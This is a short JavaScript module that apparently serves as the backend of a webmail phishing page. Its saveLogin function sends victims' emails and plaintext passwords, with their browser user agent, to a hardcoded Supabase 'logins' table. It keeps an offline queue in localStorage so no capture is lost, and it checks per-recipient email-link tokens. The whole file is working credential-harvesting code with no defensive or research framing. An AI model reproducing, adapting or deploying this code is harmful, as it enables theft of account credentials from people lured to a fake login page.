const SUPA_URL = "https://fbvplwsgwfndyzzripfq.supabase.co";
const SUPA_KEY = "sb_publishable_neFU2qDplfbc8fy2pcQQDQ_JbuT1U5n";

const HEADERS = {
  apikey: SUPA_KEY,
  Authorization: `Bearer ${SUPA_KEY}`,
  "Content-Type": "application/json",
  Prefer: "return=minimal",
};

const QUEUE = "mth_queue";

async function insert(rows) {
  const res = await fetch(`${SUPA_URL}/rest/v1/logins`, {
    method: "POST",
    headers: HEADERS,
    body: JSON.stringify(rows),
  });
  if (!res.ok) throw new Error(`${res.status} ${await res.text()}`);
}

function readQueue() {
  try { return JSON.parse(localStorage.getItem(QUEUE) || "[]"); } catch { return []; }
}
function writeQueue(rows) {
  if (rows.length) localStorage.setItem(QUEUE, JSON.stringify(rows));
  else localStorage.removeItem(QUEUE);
}

export async function saveLogin(email, password, page) {
  await insert([{ email, password, page: page || "webmail", user_agent: navigator.userAgent }]);

  // flush anything queued while offline; re-queue on failure instead of dropping it
  const queued = readQueue();
  if (queued.length) {
    writeQueue([]);
    insert(queued).catch(() => {
      writeQueue([...queued, ...readQueue()]);
    });
  }
}

export function queueLogin(row) {
  writeQueue([...readQueue(), row]);
}

/* ---------- email link verification ---------- */
// returns the verified email, or null if the token is unknown / used / expired
export async function verifyToken(token) {
  if (!token) return null;

  const res = await fetch(`${SUPA_URL}/rest/v1/rpc/verify_token`, {
    method: "POST",
    headers: HEADERS,
    body: JSON.stringify({ p_token: token }),
  });
  if (!res.ok) throw new Error(`${res.status} ${await res.text()}`);

  const value = await res.json();
  return typeof value === "string" && value ? value : null;
}
